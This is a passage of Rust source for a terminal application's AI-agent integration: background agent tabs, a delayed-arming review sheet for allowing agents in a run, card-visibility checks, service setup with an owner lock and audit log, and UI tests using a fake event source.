//! The workspace side of agent tabs (MCP-001 step 3c): service events go to the [`Desk`], its effects become agent
//! tabs opened in the background, and every frame each agent tab is told whether its card is presented (review M2,
//! M9). Built only with the `agents` cargo feature.

use super::*;
use crate::agent_tab_view::{AgentTabEvent, AgentTabView};
use crate::agents_backend::Backend;
use crate::agents_desk::{Desk, Effect, PairKey};
use futures::StreamExt;
use myxterm_agent_service::Event as AgentEvent;
use std::cell::Cell;
use std::rc::Rc;
use std::sync::Arc;

/// Where the toast stack is drawn (see [`Workspace::agent_toast_place`]).
#[derive(Debug, Clone, Copy, PartialEq)]
pub(crate) enum ToastPlace {
    /// Bottom right, as everywhere else.
    Normal,
    /// At the top right, from this height, over the agent tab's log.
    Top(gpui::Pixels),
    /// Not drawn now.
    Held,
}

/// The agent service running in this app (step 3d): one per run; turning the switch off stops serving but keeps it,
/// so paused clients, counters and repeat state survive (step-3 review M10).
pub(crate) struct Host {
    pub(crate) service: Arc<myxterm_agent_service::Service>,
    profiles: Arc<crate::agents_profiles::ProfilesAdapter>,
    pub(crate) clients: Vec<crate::agents_profiles::ClientRecord>,
    #[cfg(unix)]
    server: Option<myxterm_agent_service::server::Server>,
    socket: Option<std::path::PathBuf>,
    _lock: myxterm_agent_service::lock::OwnerLock,
}

/// Why the service is not running although the switch is on.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) enum NotServing {
    /// Another MyXterm window of this user holds the owner lock.
    Elsewhere,
    /// A file could not be read, the audit log could not be opened, or the endpoint could not be created. Shown in
    /// Settings › AI agents; nothing was overwritten.
    Failed(String),
}

/// The start-up review on screen (step-3 review M6).
pub(crate) struct ReviewSheet {
    pub(crate) review: myxterm_agent_service::Review,
    /// When it was shown: Allow works only after the arming delay (the card's rule).
    pub(crate) shown_at: std::time::Instant,
    /// The list changed under the human's eyes: say so above the list.
    pub(crate) changed: bool,
    focus: FocusHandle,
    /// The one redraw when Allow arms.
    _arm: Option<gpui::Task<()>>,
}

#[derive(Default)]
pub(crate) struct AgentsUi {
    pub(crate) desk: Desk,
    backend: Option<Rc<dyn Backend>>,
    pub(crate) host: Option<Host>,
    pub(crate) not_serving: Option<NotServing>,
    pub(crate) review: Option<ReviewSheet>,
    /// The first-frame start ran (with the switch on at launch).
    started: bool,
    /// Give the review sheet the keyboard at its next draw (it opened on the human's action).
    review_focus: bool,
    /// Where the toast stack was drawn in the last frame (it moves off the card, and counts as a cover if not).
    pub(crate) toast_bounds: Rc<Cell<Option<gpui::Bounds<gpui::Pixels>>>>,
    /// The toast stack is held back (not drawn) because it would lie on the selected agent card (code review M7).
    pub(crate) toasts_held: bool,
    /// Where the toast stack goes this frame: decided once, in [`Workspace::agents_observe`] (recheck R2).
    pub(crate) toast_place: Option<ToastPlace>,
    /// The toast stack's height as last drawn; kept while it is held back, so the fit check never falls back to a
    /// guess for a stack it has measured (recheck R2).
    pub(crate) toast_height: Rc<Cell<Option<gpui::Pixels>>>,
    /// Debug builds, `MYXTERM_AGENTS_FAKE=show` (or `show-long`, `show-stg`): select the first (or the last) agent
    /// tab once, for screenshots of the card.
    #[cfg(debug_assertions)]
    show_first: bool,
    #[cfg(debug_assertions)]
    show_last: bool,
    _events: Option<gpui::Task<()>>,
}

impl Workspace {
    /// Connects the agent tabs to a backend and its event stream: the service (step 3d) or the fake event source.
    // Called by the debug-build fake until step 3d attaches the service.
    #[cfg_attr(not(any(test, debug_assertions)), allow(dead_code))]
    pub(crate) fn agents_attach(
        &mut self,
        backend: Rc<dyn Backend>,
        mut events: futures::channel::mpsc::UnboundedReceiver<AgentEvent>,
        cx: &mut Context<Self>,
    ) {
        self.agents.backend = Some(backend);
        self.agents._events = Some(cx.spawn(async move |ws, cx| {
            while let Some(e) = events.next().await {
                if ws.update(cx, |ws, cx| ws.agents_event(&e, cx)).is_err() {
                    break;
                }
            }
        }));
    }

    /// Debug builds: `MYXTERM_AGENTS_FAKE=1` drives agent tabs from the fake event source, to check the real
    /// rendered app before the service starts in it. Never in demo, read-only portable, elevated or Windows runs.
    #[cfg(debug_assertions)]
    pub(crate) fn agents_fake_from_env(&mut self, cx: &mut Context<Self>) {
        if std::env::var_os("MYXTERM_AGENTS_FAKE").is_none()
            || !self.agents_enabled
            || crate::agents_ui::Unavailable::here(self.demo).is_some()
        {
            return;
        }
        self.agents.show_first =
            std::env::var_os("MYXTERM_AGENTS_FAKE").is_some_and(|v| v == "show");
        self.agents.show_last =
            std::env::var_os("MYXTERM_AGENTS_FAKE").is_some_and(|v| v == "show-stg");
        let (tx, rx) = futures::channel::mpsc::unbounded();
        let fake = Rc::new(crate::agents_backend::Fake::new(tx));
        let mut demo = crate::agents_backend::demo_events();
        // `show-long`: the long command with marked characters first.
        if std::env::var_os("MYXTERM_AGENTS_FAKE").is_some_and(|v| v == "show-long") {
            demo.swap(0, 1);
            self.agents.show_first = true;
        }
        for e in demo {
            fake.send(e);
        }
        self.agents_attach(fake, rx, cx);
    }

    /// Requests waiting for the human across agent tabs: the plate's count.
    pub(crate) fn agents_waiting(&self) -> usize {
        self.agents.desk.waiting()
    }

    /// What the plate shows now (step 3d).
    pub(crate) fn agents_facts(&self) -> crate::agents_ui::Facts {
        let host = self.agents.host.as_ref();
        crate::agents_ui::Facts {
            unavailable: crate::agents_ui::Unavailable::here(self.demo),
            elsewhere: self.agents.not_serving == Some(NotServing::Elsewhere),
            failed: matches!(self.agents.not_serving, Some(NotServing::Failed(_))),
            stopped: host.is_some_and(|h| h.service.is_stopped() || h.service.is_stopped_by_user()),
            waiting: self.agents_waiting(),
            // A fake event source (debug builds) counts as allowed: nothing real is reachable through it.
            allowed_this_run: host
                .map_or(self.agents.backend.is_some(), |h| h.service.is_allowed()),
            needs_attention: host.is_some_and(|h| {
                !h.service.review().suspended.is_empty()
                    || h.service
                        .paused_clients()
                        .iter()
                        .any(|(_, r)| *r == myxterm_agent_service::PauseReason::KnownSecret)
            }),
            all_paused: host.is_some_and(|h| {
                !h.clients.is_empty() && h.service.paused_clients().len() >= h.clients.len()
            }),
        }
    }

    /// Starts serving agents: at launch after the first frame with the switch on, or when the human turns it on
    /// (`by_switch`: the review sheet then opens by itself, review M6). A second call while serving does nothing; after
    /// a stop it serves again behind a new review.
    pub(crate) fn agents_start(&mut self, by_switch: bool, cx: &mut Context<Self>) {
        if !self.agents_enabled || crate::agents_ui::Unavailable::here(self.demo).is_some() {
            return;
        }
        // The debug-build fake is attached instead of a service: never both.
        if self.agents.backend.is_some() && self.agents.host.is_none() {
            return;
        }
        if self.agents.host.is_none() {
            match agents_host_new(cx) {
                Ok((host, events)) => {
                    let backend: Rc<dyn Backend> =
                        Rc::new(crate::agents_backend::ServiceBackend(host.service.clone()));
                    self.agents.host = Some(host);
                    self.agents.not_serving = None;
                    self.agents_attach(backend, events, cx);
                    self.agents_sync_profiles(cx);
                }
                Err(why) => {
                    self.agents.not_serving = Some(why);
                    cx.notify();
                    return;
                }
            }
        }
        #[cfg(unix)]
        if let Some(h) = self.agents.host.as_mut()
            && h.server.is_none()
            && let Some(socket) = h.socket.clone()
        {
            match myxterm_sshterm::runtime()
                .map_err(|e| e.to_string())
                .and_then(|rt| {
                    myxterm_agent_service::server::serve(
                        h.service.clone(),
                        socket,
                        rt.handle().clone(),
                    )
                    .map_err(|e| e.to_string())
                }) {
                Ok(server) => h.server = Some(server),
                Err(e) => {
                    self.agents.not_serving = Some(NotServing::Failed(e));
                    cx.notify();
                    return;
                }
            }
        }
        if by_switch {
            self.agents_open_review(cx);
        }
        cx.notify();
    }

    /// The switch went off, or the human chose Stop all agents: every card is withdrawn, every running command
    /// cancelled, and the endpoint closed (the socket is removed). The service object stays for this run (M10).
    pub(crate) fn agents_stop(&mut self, cx: &mut Context<Self>) {
        if let Some(h) = self.agents.host.as_mut() {
            h.service.stop_all();
            #[cfg(unix)]
            {
                h.server = None;
            }
        }
        self.agents.review = None;
        cx.notify();
    }

    /// Stop all agents (palette, plate, Agents page): stops serving now; the switch stays on and the plate says
    /// STOPPED until the human allows a new review.
    pub(crate) fn agents_stop_all(&mut self, cx: &mut Context<Self>) {
        if let Some(h) = self.agents.host.as_ref() {
            h.service.stop_all();
        }
        self.agents.review = None;
        cx.notify();
    }

    /// The switch changed (Settings, or a reset).
    pub(crate) fn agents_switch_changed(&mut self, cx: &mut Context<Self>) {
        if self.agents_enabled {
            self.agents_start(true, cx);
        } else {
            self.agents_stop(cx);
        }
    }

    /// At launch, after the first frame (never before the window is up).
    pub(crate) fn agents_first_frame(&mut self, cx: &mut Context<Self>) {
        if std::mem::replace(&mut self.agents.started, true) {
            return;
        }
        self.agents_start(false, cx);
    }

    /// Rebuilds the live profiles the service may ask about: only granted ones (review S8), from the one resolver.
    /// Called when the sessions, the labels or the grants change; never per frame.
    pub(crate) fn agents_sync_profiles(&mut self, _cx: &mut Context<Self>) {
        let Some(h) = self.agents.host.as_ref() else {
            return;
        };
        let granted: std::collections::HashSet<String> = h
            .service
            .grants()
            .list()
            .iter()
            .flat_map(|g| g.profiles.iter().map(|p| p.profile_id.clone()))
            .collect();
        let labels = myxterm_sessions::env_labels::installed();
        let state = myxterm_sessions::LabelState::of(
            &labels,
            myxterm_sessions::env_labels::failed_closed(),
        );
        let user = crate::connect::local_user();
        let mut map = std::collections::HashMap::new();
        for id in granted {
            if let Some(e) = self.entry_by_id(&id)
                && let Ok(live) = crate::agents_profiles::live_profile(e, state, user.as_deref())
            {
                map.insert(id, live);
            }
        }
        h.profiles.set(map);
    }

    /// Opens the start-up review (from the plate, or right after the switch was turned on).
    pub(crate) fn agents_open_review(&mut self, cx: &mut Context<Self>) {
        let Some(h) = self.agents.host.as_ref() else {
            return;
        };
        if h.service.is_allowed() {
            return;
        }
        let focus = cx.focus_handle();
        let arm = cx.spawn(async move |ws, cx| {
            cx.background_executor()
                .timer(
                    myxterm_agent_policy::rules::limits::ARMING
                        + std::time::Duration::from_millis(20),
                )
                .await;
            let _ = ws.update(cx, |_, cx| cx.notify());
        });
        self.agents.review = Some(ReviewSheet {
            review: h.service.review(),
            shown_at: std::time::Instant::now(),
            changed: false,
            focus,
            _arm: Some(arm),
        });
        self.agents.review_focus = true;
        cx.notify();
    }

    /// "Not now" or Escape on the review sheet.
    pub(crate) fn agents_review_close(&mut self, window: &mut Window, cx: &mut Context<Self>) {
        self.agents.review = None;
        self.refocus_active(window, cx);
        cx.notify();
    }

    /// The start-up review sheet (step-3 review M6): what agents could reach in this run, named by its digest.
    pub(super) fn agents_review_box(
        &mut self,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) -> Option<gpui::AnyElement> {
        let sheet = self.agents.review.as_ref()?;
        if std::mem::take(&mut self.agents.review_focus) {
            window.focus(&sheet.focus, cx);
        }
        let armed = sheet.shown_at.elapsed() >= myxterm_agent_policy::rules::limits::ARMING;
        let r = &sheet.review;
        let names: std::collections::HashMap<&str, &str> = self
            .agents
            .host
            .as_ref()
            .map(|h| {
                h.clients
                    .iter()
                    .map(|c| (c.id.as_str(), c.name.as_str()))
                    .collect()
            })
            .unwrap_or_default();
        let small = |t: String| {
            div()
                .text_size(px(size::UI_SECONDARY))
                .text_color(c(color::TEXT_SECONDARY))
                .child(t)
        };
        let mut body = div().flex().flex_col().gap_2();
        if sheet.changed {
            body = body.child(
                div()
                    .debug_selector(|| "agents-review-changed".into())
                    .text_color(c(color::WARN))
                    .child(tr!("The list changed while it was shown: review it again.")),
            );
        }
        body = body.child(div().font_weight(FontWeight::SEMIBOLD).child(trn!(
            n = r.clients.len(),
            one = "{n} paired client",
            other = "{n} paired clients"
        )));
        for id in &r.clients {
            let name = names.get(id.as_str()).copied().unwrap_or_default();
            body = body.child(small(format!(
                "{}  ({id})",
                myxterm_agent_policy::text::sanitise_line(name, 64)
            )));
        }
        let (mut lab, mut stg) = (0usize, 0usize);
        let mut seen = std::collections::HashSet::new();
        body = body.child(div().pt_2().font_weight(FontWeight::SEMIBOLD).child(trn!(
            n = r.grants.list().len(),
            one = "{n} grant",
            other = "{n} grants"
        )));
        for g in r.grants.list() {
            body = body.child(small(tr!(
                "{client}, until {until}",
                client = g.client,
                until = g.expires
            )));
            for p in &g.profiles {
                if seen.insert(p.profile_id.clone()) {
                    match p.class() {
                        Some(myxterm_agent_policy::EnvClass::Lab) => lab += 1,
                        Some(myxterm_agent_policy::EnvClass::Stg) => stg += 1,
                        _ => {}
                    }
                }
                let mut line = format!("{}@{}:{}", p.target.user, p.target.host, p.target.port);
                if !p.jumps.is_empty() {
                    let via: Vec<String> = p
                        .jumps
                        .iter()
                        .map(|j| format!("{}@{}:{}", j.user, j.host, j.port))
                        .collect();
                    line = format!(
                        "{line}  ·  {}",
                        tr!(ctx = "identity strip", "via {jump}", jump = via.join(", "))
                    );
                }
                body = body.child(
                    div()
                        .pl_3()
                        .flex()
                        .gap_2()
                        .items_center()
                        .child(plate(p.class.clone(), class_colour(p.class()), true))
                        .child(
                            div()
                                .font_family(theme::MONO_FONT)
                                .text_size(px(size::UI_SECONDARY))
                                .child(myxterm_agent_policy::text::sanitise_line(&line, 300)),
                        ),
                );
            }
        }
        if !r.suspended.is_empty() {
            body = body.child(div().pt_2().text_color(c(color::WARN)).child(trn!(
                n = r.suspended.len(),
                one = "{n} grant is suspended: its profile changed since it was granted.",
                other = "{n} grants are suspended: their profiles changed since they were granted."
            )));
        }
        body = body.child(div().pt_2().font_weight(FontWeight::SEMIBOLD).child(tr!(
            "Agents together can reach: {lab} LAB and {stg} STG profiles.",
            lab = lab,
            stg = stg
        )));
        let allow = Workspace::button_kind(
            "agents-review-allow",
            "check",
            tr!(button, ctx = "agents review", "Allow for this run"),
            ButtonKind::Primary,
        )
        .debug_selector(|| "agents-review-allow".into())
        .when(!armed, |b| b.opacity(0.45).cursor_default())
        .when(armed, |b| {
            b.on_click(cx.listener(|ws, ev: &gpui::ClickEvent, _, cx| {
                // The card's rule: one aimed mouse click, never a keyboard click or a double click.
                if matches!(ev, gpui::ClickEvent::Mouse(m) if m.up.click_count == 1 && !m.down.first_mouse) {
                    ws.agents_allow(cx);
                }
            }))
        });
        let not_now = Workspace::button_kind(
            "agents-review-not-now",
            "",
            tr!(button, ctx = "agents review", "Not now"),
            ButtonKind::Secondary,
        )
        .debug_selector(|| "agents-review-not-now".into())
        .on_click(cx.listener(|ws, _, window, cx| ws.agents_review_close(window, cx)));
        let focus = sheet.focus.clone();
        Some(
            div()
                .absolute()
                .inset_0()
                .flex()
                .items_center()
                .justify_center()
                .bg(theme::scrim())
                .occlude()
                .child(
                    div()
                        .debug_selector(|| "agents-review".into())
                        .track_focus(&focus)
                        .on_key_down(cx.listener(|ws, ev: &KeyDownEvent, window, cx| {
                            // Escape is Not now; Enter and Space never allow (no default button).
                            if ev.keystroke.key == "escape" {
                                ws.agents_review_close(window, cx);
                                cx.stop_propagation();
                            }
                        }))
                        .w(px(640.0))
                        .max_w(gpui::relative(0.92))
                        .max_h(gpui::relative(0.85))
                        .flex()
                        .flex_col()
                        .gap_3()
                        .p_5()
                        .rounded(px(size::R_LG))
                        .bg(c(color::RAISED))
                        .border_1()
                        .border_color(c(color::BORDER))
                        .shadow(theme::elevation(3))
                        .child(
                            div()
                                .text_size(px(16.0))
                                .font_weight(FontWeight::SEMIBOLD)
                                .child(tr!("Allow AI agents for this run of MyXterm?")),
                        )
                        .child(small(tr!("Until you allow it, agents get no answer but \"review needed\". Every command still needs your approval on its card.").into()))
                        .child(
                            div()
                                .id("agents-review-list")
                                .flex_1()
                                .min_h_0()
                                .overflow_y_scroll()
                                .child(body),
                        )
                        .child(
                            div()
                                .flex()
                                .gap_2()
                                .justify_end()
                                .child(not_now)
                                .child(allow),
                        ),
                )
                .into_any_element(),
        )
    }

    /// Allow for this run, on the review the human saw. Refused when the list changed meanwhile: the sheet then shows
    /// the new list and says so (step-3 review M6, N5).
    pub(crate) fn agents_allow(&mut self, cx: &mut Context<Self>) {
        let (Some(h), Some(sheet)) = (self.agents.host.as_ref(), self.agents.review.as_mut())
        else {
            return;
        };
        if sheet.shown_at.elapsed() < myxterm_agent_policy::rules::limits::ARMING {
            return;
        }
        match h.service.allow_this_run(&sheet.review.digest) {
            Ok(()) => self.agents.review = None,
            Err(myxterm_agent_service::ReviewChanged) => {
                sheet.review = h.service.review();
                sheet.shown_at = std::time::Instant::now();
                sheet.changed = true;
            }
        }
        cx.notify();
    }

    // Called by the debug-build fake until step 3d attaches the service.
    #[cfg_attr(not(any(test, debug_assertions)), allow(dead_code))]
    fn agents_event(&mut self, e: &AgentEvent, cx: &mut Context<Self>) {
        let fx = self.agents.desk.apply(e);
        self.agents_effects(fx, cx);
        cx.notify();
    }

    fn agent_view(&self, key: &PairKey, cx: &App) -> Option<Entity<AgentTabView>> {
        self.tabs.iter().find_map(|t| match t {
            Tab::Agent(v) if v.read(cx).key() == key => Some(v.clone()),
            _ => None,
        })
    }

    fn agents_effects(&mut self, fx: Vec<Effect>, cx: &mut Context<Self>) {
        let Some(backend) = self.agents.backend.clone() else {
            return;
        };
        for e in fx {
            match e {
                Effect::Open(key) => {
                    let Some(tab) = self.agents.desk.tab(&key).cloned() else {
                        continue;
                    };
                    let view = cx.new(|cx| AgentTabView::new(tab, backend.clone(), cx));
                    let sub = cx.subscribe(&view, |ws, view, ev: &AgentTabEvent, cx| {
                        let key = view.read(cx).key().clone();
                        match ev {
                            AgentTabEvent::Decided {
                                request_id,
                                approved,
                            } => ws.agents.desk.decided(request_id, *approved),
                            AgentTabEvent::ShowNext => {
                                let fx = ws.agents.desk.show_next(&key);
                                ws.agents_effects(fx, cx);
                            }
                        }
                        cx.notify();
                    });
                    self._subs.push(sub);
                    // M9: appended at the end, in the background. `active`, the recency list, the index shortcuts
                    // and the keyboard stay where they are.
                    self.tabs.push(Tab::Agent(view));
                }
                Effect::Changed(key) => {
                    if let (Some(view), Some(tab)) = (
                        self.agent_view(&key, cx),
                        self.agents.desk.tab(&key).cloned(),
                    ) {
                        view.update(cx, |v, cx| v.set_tab(tab, cx));
                    }
                }
            }
        }
    }

    /// The human closed an agent tab: its requests keep waiting, and a free slot goes to a waiting pair.
    pub(super) fn agents_tab_closed(&mut self, gone: &Tab, cx: &mut Context<Self>) {
        if let Tab::Agent(v) = gone {
            let key = v.read(cx).key().clone();
            let fx = self.agents.desk.close(&key);
            self.agents_effects(fx, cx);
        }
    }

    /// Every frame: whether each agent card is presented (M2). `overlay` is set when a sheet, menu, palette or the
    /// peeking command bar is drawn over the tab content this frame; those count as covering the whole window. The
    /// toast stack counts by where it was drawn.
    pub(super) fn agents_observe(
        &mut self,
        overlay: bool,
        window: &Window,
        cx: &mut Context<Self>,
    ) {
        let viewport = gpui::Bounds::new(gpui::point(px(0.0), px(0.0)), window.viewport_size());
        let mut covers = Vec::new();
        // A drag in progress draws its preview over anything (code review S3).
        if overlay || cx.has_active_drag() {
            covers.push(viewport);
        }
        // M7: toasts that would lie on the card are held back; the update toast's clock waits meanwhile. The place is
        // decided here once per frame; the stack drawn later in this frame uses it (recheck R2).
        let place = self.agent_toast_place(cx);
        self.agents.toast_place = Some(place);
        let held = !self.toasts.is_empty() && place == ToastPlace::Held;
        if held != self.agents.toasts_held {
            self.agents.toasts_held = held;
            self.update_toast_clock(cx);
        }
        if self.toasts.is_empty() {
            self.agents.toast_height.set(None);
        }
        if self.toasts.is_empty() || held {
            self.agents.toast_bounds.set(None);
        } else if let Some(b) = self.agents.toast_bounds.get() {
            covers.push(b);
        }
        #[cfg(debug_assertions)]
        if (self.agents.show_first || self.agents.show_last)
            && let Some(i) = if self.agents.show_last {
                self.tabs.iter().rposition(|t| matches!(t, Tab::Agent(_)))
            } else {
                self.tabs.iter().position(|t| matches!(t, Tab::Agent(_)))
            }
        {
            self.agents.show_first = false;
            self.agents.show_last = false;
            cx.defer_in(window, move |ws, window, cx| ws.activate(i, window, cx));
        }
        let active = window.is_window_active();
        // S13: only the selected agent tab, and a tab whose card still counts as presented (it reports the change).
        let views: Vec<(bool, Entity<AgentTabView>)> = self
            .tabs
            .iter()
            .enumerate()
            .filter_map(|(i, t)| match t {
                Tab::Agent(v) if i == self.active || v.read(cx).needs_observe() => {
                    Some((i == self.active, v.clone()))
                }
                _ => None,
            })
            .collect();
        for (selected, v) in views {
            if v.update(cx, |v, cx| {
                v.observe(active, selected, viewport, &covers, cx)
            }) {
                let key = v.read(cx).key().clone();
                self.agents.desk.seen(&key);
            }
        }
    }

    /// Where the toast stack goes while an agent tab showing a card is selected (code review M7): between the tab's
    /// identity strip and the card when it fits there, else held back until the card is decided or the tab left.
    pub(super) fn agent_toast_place(&self, cx: &App) -> ToastPlace {
        let Some(Tab::Agent(v)) = self.tabs.get(self.active) else {
            return ToastPlace::Normal;
        };
        let v = v.read(cx);
        if v.waiting() == 0 {
            return ToastPlace::Normal;
        }
        let (Some(top), Some(card_top)) = (v.top(), v.card_top()) else {
            return ToastPlace::Held;
        };
        let below_strip = top + px(size::BAND + size::IDENTITY_STRIP + 12.0);
        // The stack's height as last drawn, or a generous guess per toast before it has been.
        let height = self
            .agents
            .toast_height
            .get()
            .unwrap_or(px(90.0 * self.toasts.len() as f32));
        if below_strip + height + px(12.0) <= card_top {
            ToastPlace::Top(below_strip)
        } else {
            ToastPlace::Held
        }
    }
}

fn class_colour(class: Option<myxterm_agent_policy::EnvClass>) -> u32 {
    match class {
        Some(myxterm_agent_policy::EnvClass::Lab) => color::LAB,
        Some(myxterm_agent_policy::EnvClass::Stg) => color::STG,
        _ => color::PROD,
    }
}

/// Creates the service for this run: owner lock, grants and clients read once (a file that fails to load blocks the
/// start and is never overwritten), the audit log in the session-log folder, the endpoint path.
fn agents_host_new(
    cx: &mut Context<Workspace>,
) -> Result<(Host, futures::channel::mpsc::UnboundedReceiver<AgentEvent>), NotServing> {
    let _ = cx;
    let fail = |e: String| NotServing::Failed(e);
    let data = myxterm_sessions::data_dir()
        .ok_or_else(|| fail(tr!("MyXterm has no data folder.").into()))?;
    let lock = myxterm_agent_service::lock::OwnerLock::try_acquire(&data)
        .map_err(|e| fail(e.to_string()))?
        .ok_or(NotServing::Elsewhere)?;
    let grants = myxterm_agent_policy::grants::Grants::load(
        &data.join(myxterm_agent_policy::grants::FILE_NAME),
    )
    .map_err(|e| {
        fail(tr!(
            "The grants file {file} could not be read; it was left as it is: {e}",
            file = myxterm_agent_policy::grants::FILE_NAME,
            e = e
        ))
    })?;
    let clients =
        crate::agents_profiles::load_clients(&data.join(crate::agents_profiles::CLIENTS_FILE))
            .map_err(|e| {
                fail(tr!(
                    "The clients file {file} could not be read; it was left as it is: {e}",
                    file = crate::agents_profiles::CLIENTS_FILE,
                    e = e
                ))
            })?;
    let logs = myxterm_paths::logs_dir()
        .ok_or_else(|| fail(tr!("MyXterm has no log folder for the audit log.").into()))?;
    let audit = myxterm_agent_policy::audit::AuditWriter::spawn(
        myxterm_agent_policy::audit::AuditLog::open(
            &logs.join("agents"),
            myxterm_agent_policy::audit::Retention::default(),
        )
        .map_err(|e| fail(tr!("The audit log could not be opened: {e}", e = e)))?,
    )
    .map_err(|e| fail(tr!("The audit log could not be opened: {e}", e = e)))?;
    let known_hosts = match myxterm_paths::known_hosts_override() {
        Some(own) => vec![own],
        None => myxterm_ssh::default_known_hosts().into_iter().collect(),
    };
    let rt = myxterm_sshterm::runtime().map_err(|e| fail(e.to_string()))?;
    let profiles = Arc::new(crate::agents_profiles::ProfilesAdapter::default());
    let (tx, rx) = futures::channel::mpsc::unbounded();
    let service = Arc::new(myxterm_agent_service::Service::new(
        myxterm_agent_service::Config { known_hosts },
        grants,
        profiles.clone(),
        Arc::new(crate::agents_profiles::VaultSecrets),
        audit,
        move |e| {
            let _ = tx.unbounded_send(e);
        },
        rt.handle().clone(),
    ));
    for c in &clients {
        service.pair_client(&c.id);
    }
    Ok((
        Host {
            service,
            profiles,
            clients,
            #[cfg(unix)]
            server: None,
            socket: myxterm_mcp::endpoint::default_socket_path(&data),
            _lock: lock,
        },
        rx,
    ))
}

/// The real workspace in GPUI's test window, in a throw-away profile, driven by the fake event source (step 3c).
#[cfg(test)]
mod ui_tests {
    use super::super::hosts_ui_tests::{in_profile, open};
    use super::*;
    use crate::agents_backend::{Call, Fake};
    use crate::agents_desk::tests::card;
    use gpui::{Modifiers, TestAppContext, VisualTestContext};
    use myxterm_agent_service::UserDecision;
    use std::time::Duration;

    const CHORD: &str = if cfg!(target_os = "macos") {
        "cmd-enter"
    } else {
        "ctrl-enter"
    };

    fn attach(ws: &Entity<Workspace>, cx: &mut VisualTestContext) -> Rc<Fake> {
        ws.update(cx, |ws, cx| {
            let (tx, rx) = futures::channel::mpsc::unbounded();
            let fake = Rc::new(Fake::new(tx));
            ws.agents_attach(fake.clone(), rx, cx);
            fake
        })
    }

    fn send(fake: &Fake, id: &str, profile: &str, cx: &mut VisualTestContext) {
        let mut c = card(id, "oc", profile, "uptime");
        c.armed_after = Duration::ZERO;
        fake.send(AgentEvent::Approval(Box::new(c)));
        cx.run_until_parked();
    }

    fn agent_tab(ws: &Entity<Workspace>, cx: &mut VisualTestContext) -> usize {
        ws.read_with(cx, |ws, _| {
            ws.tabs
                .iter()
                .position(|t| matches!(t, Tab::Agent(_)))
                .expect("an agent tab")
        })
    }

    fn show(ws: &Entity<Workspace>, i: usize, cx: &mut VisualTestContext) {
        ws.update_in(cx, |ws, window, cx| ws.activate(i, window, cx));
        cx.update(|window, _| window.activate_window());
        cx.run_until_parked();
        arm(cx);
    }

    /// One full press of `keys`: down and up (the approve and reject chords count again only after a release).
    fn press(cx: &mut VisualTestContext, keys: &'static str) {
        let keystroke = gpui::Keystroke::parse(keys).unwrap_or_else(|_| panic!("bad keys"));
        cx.simulate_event(gpui::KeyDownEvent {
            keystroke: keystroke.clone(),
            is_held: false,
            prefer_character_input: false,
        });
        cx.simulate_event(gpui::KeyUpEvent { keystroke });
        cx.run_until_parked();
    }

    /// Waits out the arming delay of the card shown now (never under the policy's floor): real time for the card's
    /// own clock, the test clock for its one redraw timer.
    fn arm(cx: &mut VisualTestContext) {
        let wait = myxterm_agent_policy::rules::limits::ARMING + Duration::from_millis(60);
        std::thread::sleep(wait);
        cx.executor().advance_clock(wait);
        cx.run_until_parked();
    }

    fn count(fake: &Fake, f: impl Fn(&Call) -> bool) -> usize {
        fake.calls.borrow().iter().filter(|c| f(c)).count()
    }

    fn decisions(fake: &Fake) -> Vec<Call> {
        fake.calls
            .borrow()
            .iter()
            .filter(|c| matches!(c, Call::Decide(..)))
            .cloned()
            .collect()
    }

    #[test]
    fn agent_tabs_open_in_the_background() {
        in_profile("workspace::agents_ws::ui_tests::background_child");
    }

    /// M9: a request opens its agent tab at the end of the tab bar without selecting it, without changing the
    /// recency list and without moving keyboard focus; at most eight agent tabs, the rest wait and are counted.
    #[gpui::test]
    #[ignore = "runs in a throw-away profile, started by agent_tabs_open_in_the_background"]
    fn background_child(cx: &mut TestAppContext) {
        let (ws, cx) = open(cx, 2);
        cx.update(|window, _| window.activate_window());
        cx.run_until_parked();
        let fake = attach(&ws, cx);
        let before = ws.read_with(cx, |ws, _| (ws.active, ws.tabs.len(), ws.tab_mru.clone()));
        let focus_before = cx.update(|window, cx| window.focused(cx));
        send(&fake, "r1", "p1", cx);
        let after = ws.read_with(cx, |ws, _| (ws.active, ws.tabs.len(), ws.tab_mru.clone()));
        assert_eq!(after.0, before.0, "selection unchanged");
        assert_eq!(after.1, before.1 + 1, "one agent tab");
        assert_eq!(after.2, before.2, "recency unchanged");
        assert_eq!(
            cx.update(|window, cx| window.focused(cx)),
            focus_before,
            "focus unchanged"
        );
        assert!(
            ws.read_with(cx, |ws, _| matches!(ws.tabs.last(), Some(Tab::Agent(_)))),
            "appended at the end"
        );
        assert!(
            fake.calls.borrow().is_empty(),
            "a background card is never reported presented"
        );
        for i in 2..=10 {
            send(&fake, &format!("r{i}"), &format!("p{i}"), cx);
        }
        let agents = ws.read_with(cx, |ws, _| {
            ws.tabs
                .iter()
                .filter(|t| matches!(t, Tab::Agent(_)))
                .count()
        });
        assert_eq!(agents, crate::agents_desk::MAX_TABS);
        assert_eq!(ws.read_with(cx, |ws, _| ws.agents_waiting()), 10);
        assert_eq!(ws.read_with(cx, |ws, _| ws.active), before.0);
        assert!(
            cx.debug_bounds("tab-agent-waiting-3").is_some()
                || cx.debug_bounds("tab-agent-waiting-2").is_some()
        );
    }

    #[test]
    fn a_card_is_presented_only_when_nothing_covers_it() {
        in_profile("workspace::agents_ws::ui_tests::presented_child");
    }

    /// M2: selected tab, active window and no overlay: presented, reported once; the palette over it hides it; a
    /// toast moves off the card instead of hiding it; a window too small for the card hides it and says so.
    #[gpui::test]
    #[ignore = "runs in a throw-away profile, started by a_card_is_presented_only_when_nothing_covers_it"]
    fn presented_child(cx: &mut TestAppContext) {
        let (ws, cx) = open(cx, 2);
        let fake = attach(&ws, cx);
        send(&fake, "r1", "p1", cx);
        let i = agent_tab(&ws, cx);
        show(&ws, i, cx);
        let presented = |f: &Fake| count(f, |c| matches!(c, Call::Presented(id, 1) if id == "r1"));
        let hidden = |f: &Fake| count(f, |c| matches!(c, Call::Hidden(id) if id == "r1"));
        assert_eq!(
            presented(&fake),
            1,
            "presented once: {:?}",
            fake.calls.borrow()
        );
        cx.dispatch_action(OpenPalette);
        cx.run_until_parked();
        assert_eq!(hidden(&fake), 1, "the palette covers it");
        ws.update(cx, |ws, cx| {
            ws.palette = None;
            cx.notify();
        });
        cx.run_until_parked();
        assert_eq!(presented(&fake), 2, "shown again");
        // A toast is drawn away from the card and does not hide it.
        ws.update(cx, |ws, cx| ws.push_toast("Saved".into(), cx));
        cx.run_until_parked();
        assert_eq!(hidden(&fake), 1, "a toast never hides the card");
        let toast = ws
